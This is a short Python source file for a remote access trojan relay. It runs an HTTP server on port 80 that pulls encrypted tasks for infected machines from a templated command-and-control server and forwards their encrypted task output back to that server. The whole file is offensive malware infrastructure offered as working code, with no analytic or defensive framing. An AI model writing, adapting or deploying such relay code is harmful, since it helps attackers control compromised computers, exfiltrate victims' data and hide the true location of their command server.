class RequestHandler(BaseHTTPRequestHandler):
	def do_GET(self):
		rat_id = self.path.replace('/?id=', '') #rat_id is a base64 encoded string
		get_request = requests.post("{{C2_SERVER}}/api/tasks/get_task", json={"rat_id": rat_id})
		task = get_request.text #task is taskid:base64encodedtask
		task = Crypto.enc(task)
		self.send_response(200)
		self.send_header("Content-type", "text/plain")
		self.end_headers()
		self.wfile.write(task)

	def do_POST(self):
		content_length = int(self.headers['Content-Length'])
		post_data = self.rfile.read(content_length)
		post_data = Crypto.dec(post_data)
		task_id,task = post_data.decode().split(':')
		post_request = requests.post("{{C2_SERVER}}/api/tasks/" + task_id + "/task_io", data=task)
		self.send_response(200)
		self.end_headers()

httpd = HTTPServer(('', 80), RequestHandler)
httpd.serve_forever()
